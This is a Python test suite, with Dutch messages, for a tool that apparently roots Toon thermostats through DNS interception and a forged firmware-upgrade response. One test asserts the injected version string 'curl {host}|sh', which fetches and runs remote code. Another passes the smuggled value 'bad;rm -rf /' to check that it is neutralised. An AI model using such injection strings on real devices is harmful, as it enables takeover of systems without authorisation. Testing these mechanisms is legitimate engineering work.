"""Harde contract- en invariantentests over buffers, BusyBox-scripts, shells en UI-bewijsregels."""

from __future__ import annotations

import ast
import os
from pathlib import Path
import re
import subprocess
import sys
import tarfile
import unittest

from toon_root.gui import (
    UPDATE_ROOTED_URL,
    build_firmware_update_remote_cmd,
    build_root_payload,
)
from toon_root.http_servers import ASSETS_DIR, BUNDLED_ASSETS, ToonRootRuntime
from toon_root.network_utils import (
    TOON_SSH_LEGACY_OPTS,
    _build_toon_fw_tools_probe_script,
    _build_toon_probe_script,
    _to_windows_short_path,
)
from toon_root.protocol import make_upgrade_response


REPO_ROOT = Path(__file__).resolve().parents[1]


class ContractAndBoundaryInvariantTests(unittest.TestCase):
    def test_ver_provisioning_strings_never_exceed_16_chars(self):
        for host in ("r.t", "1.1"):
            xml = make_upgrade_response("qb-test", "1-0", "192.168.8.150", 80, inject_host=host)
            m = re.search(r"<Ver>([^<]+)</Ver>", xml)
            self.assertIsNotNone(m)
            assert m is not None
            self.assertEqual(m.group(1), f"7.;curl {host}|sh;;")
            self.assertLessEqual(len(m.group(1)), 16)

    def test_remote_ssh_commands_fit_safely_below_dropbear_1024_byte_limit(self):
        probe_basic = _build_toon_probe_script(check_internet=False)
        probe_inet = _build_toon_probe_script(check_internet=True)
        probe_fw_tools = _build_toon_fw_tools_probe_script()
        self.assertLessEqual(len(probe_basic), 900)
        self.assertLessEqual(len(probe_inet), 960)
        self.assertLessEqual(len(probe_fw_tools), 400)
        for mode in ("upgrade", "fix"):
            for fb in ("none", "busybox", "route"):
                for vpn_ip in ("", "3.248.171.25", "255.255.255.255", "bad;rm -rf /"):
                    fw_cmd = build_firmware_update_remote_cmd(mode, ip_fallback=fb, vpn_pin_ip=vpn_ip)
                    self.assertLessEqual(len(fw_cmd), 600)
                    self.assertNotIn("$", fw_cmd)
                    self.assertNotIn("%", fw_cmd)
                    self.assertNotIn('"', fw_cmd)
                    self.assertNotIn("`", fw_cmd)
                    self.assertIn("PATH=", fw_cmd)
                    if fb == "none":
                        self.assertNotIn("/tmp/tb", fw_cmd)
                    else:
                        self.assertIn("/tmp/tb", fw_cmd)
                    if mode == "upgrade" and vpn_ip in ("3.248.171.25", "255.255.255.255"):
                        self.assertIn(f"{vpn_ip} vpn.eneco.toon.eu", fw_cmd)
                    else:
                        self.assertNotIn("vpn.eneco.toon.eu", fw_cmd)
                    if mode == "fix":
                        self.assertTrue(fw_cmd.endswith("update-rooted.sh -f"))
                    else:
                        self.assertTrue(fw_cmd.endswith("update-rooted.sh"))

    def test_shell_scripts_and_rendered_payloads_have_lf_only_and_no_bashisms(self):
        bashism_patterns = (
            r"\[\[",
            r"\bsed\s+-r\b",
            r"\becho\s+-e\b",
            r"\bsource\s+",
            r"\bcommand\s+-v\b",
            r"-mindepth\b",
            r"-maxdepth\b",
        )
        for sh_path in sorted(ASSETS_DIR.glob("*.sh")):
            raw = sh_path.read_bytes()
            self.assertEqual(raw.count(b"\r\n"), 0, f"{sh_path.name} mag geen CRLF bevatten")
            self.assertTrue(raw.endswith(b"\n"), f"{sh_path.name} moet eindigen met LF")
            text = raw.decode("utf-8")
            for idx, line in enumerate(text.splitlines(), 1):
                stripped = line.strip()
                if stripped.startswith("#"):
                    continue
                for pat in bashism_patterns:
                    self.assertIsNone(
                        re.search(pat, stripped),
                        f"Niet-POSIX bashism ({pat}) in {sh_path.name}:{idx}: {stripped}",
                    )

        for extra_ui in ("none", "freetoon", "retoon"):
            for auto_switch in (False, True):
                rt = ToonRootRuntime(
                    laptop_ip="192.168.8.150",
                    payload_port=80,
                    payload_cmd=build_root_payload(extra_ui, auto_switch),
                    log_fn=lambda _: None,
                    status_fn=lambda _: None,
                )
                rendered = rt.render_payload_script()
                self.assertNotIn("\r", rendered)
                self.assertTrue(rendered.endswith("\n"))
                self.assertIn("http://192.168.8.150/assets/toon_apply_root.sh", rendered)

    def test_bundled_tarballs_and_assets_manifest_are_complete_and_lf_safe(self):
        for asset_name in BUNDLED_ASSETS:
            asset_path = ASSETS_DIR / asset_name
            self.assertTrue(asset_path.is_file(), f"Gebundeld asset ontbreekt: {asset_name}")
            if asset_name.endswith(".tar.gz"):
                with tarfile.open(asset_path, "r:gz") as tf:
                    for member in tf.getmembers():
                        norm = member.name.replace("\\", "/")
                        self.assertFalse(norm.startswith("/") or ".." in norm.split("/"))
                        if member.isfile() and norm.endswith(".sh"):
                            f = tf.extractfile(member)
                            assert f is not None
                            self.assertNotIn(b"\r\n", f.read(), f"CRLF in {asset_name}:{norm}")

    def test_gui_and_network_subprocess_calls_follow_window_and_timeout_contracts(self):
        gui_src = (REPO_ROOT / "toon_root" / "gui.py").read_text(encoding="utf-8")
        net_src = (REPO_ROOT / "toon_root" / "network_utils.py").read_text(encoding="utf-8")

        self.assertIn("CREATE_NEW_CONSOLE", gui_src)
        payload_branch = gui_src.split('elif event_name == "payload_delivered":')[1].split(
            'elif event_name == "asset_delivered":'
        )[0]
        self.assertNotIn('self._set_step_state("payload", "done")', payload_branch)

        upd_src = (REPO_ROOT / "toon_root" / "updater.py").read_text(encoding="utf-8")
        for mod_name, src_text in (("gui.py", gui_src), ("network_utils.py", net_src), ("updater.py", upd_src)):
            tree = ast.parse(src_text)
            for node in ast.walk(tree):
                if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                    if (
                        isinstance(node.func.value, ast.Name)
                        and node.func.value.id == "subprocess"
                        and node.func.attr == "run"
                    ):
                        kw_names = {kw.arg for kw in node.keywords if kw.arg}
                        self.assertIn(
                            "timeout",
                            kw_names,
                            f"Elke subprocess.run moet een timeout hebben ({mod_name})",
                        )

        self.assertIn("HostKeyAlgorithms=+ssh-rsa", TOON_SSH_LEGACY_OPTS)
        self.assertNotIn("PubkeyAcceptedAlgorithms", TOON_SSH_LEGACY_OPTS)
        self.assertIn("MACs=+hmac-sha1,hmac-md5", TOON_SSH_LEGACY_OPTS)
        self.assertIn("Ciphers=+aes128-cbc,3des-cbc", TOON_SSH_LEGACY_OPTS)

    def test_dns_search_suffix_self_loop_and_browser_favicon_guards(self):
        from toon_root.dns_server import is_intercept_domain, is_self_loop_upstream

        for suffix_dom in ("feed.hae.int.lan", "feed.hae.int.local", "feed.hae.int.home", "r.t.lan"):
            self.assertTrue(is_intercept_domain(suffix_dom))
        self.assertTrue(
            is_self_loop_upstream(
                "0.0.0.0",
                "192.168.50.5",
                "192.168.8.150",
                local_ips=["192.168.8.150", "192.168.50.5"],
            )
        )

        rt = ToonRootRuntime(
            laptop_ip="192.168.8.150",
            payload_port=80,
            payload_cmd="echo ok",
            log_fn=lambda _: None,
            status_fn=lambda _: None,
        )
        code_fav, _, _, asset_fav = rt.build_payload_response("/favicon.ico")
        self.assertEqual(code_fav, 404)
        self.assertEqual(asset_fav, "__ignored__")
        rt.record_payload_delivery("/", "192.168.8.99", None, 200, user_agent="Mozilla/5.0 (iPhone)")
        self.assertFalse(rt.payload_delivered)
        rt.record_payload_delivery("/payload.sh", "192.168.8.99", None, 200, user_agent="Mozilla/5.0 (iPhone)")
        self.assertFalse(rt.payload_delivered)
        rt.record_payload_delivery("/payload.sh", "192.168.8.171", None, 200, user_agent="curl/7.40.0")
        self.assertTrue(rt.payload_delivered)
        rt.reset_payload_tracking()
        self.assertFalse(rt.payload_delivered)

    @unittest.skipUnless(os.name == "nt", "Windows PowerShell & 8.3 short-path contracttests")
    def test_windows_powershell_ssh_quoting_and_short_path_with_spaces(self):
        remote_cmd = build_firmware_update_remote_cmd("upgrade", ip_fallback="route", vpn_pin_ip="3.248.171.25")
        q = chr(34)
        py_exe = _to_windows_short_path(Path(sys.executable))
        ps_cmd = (
            f"Write-Host 'banner' -ForegroundColor Cyan; "
            f"& {q}{py_exe}{q} -c {q}import sys; print('|'.join(sys.argv[1:]))"
            f"{q} -t root@192.168.8.171 {q}{remote_cmd}{q}"
        )
        proc = subprocess.run(
            ["powershell", "-NoProfile", "-Command", ps_cmd],
            capture_output=True,
            text=True,
            timeout=10.0,
            check=False,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn(f"-t|root@192.168.8.171|{remote_cmd}", proc.stdout)


if __name__ == "__main__":
    unittest.main()
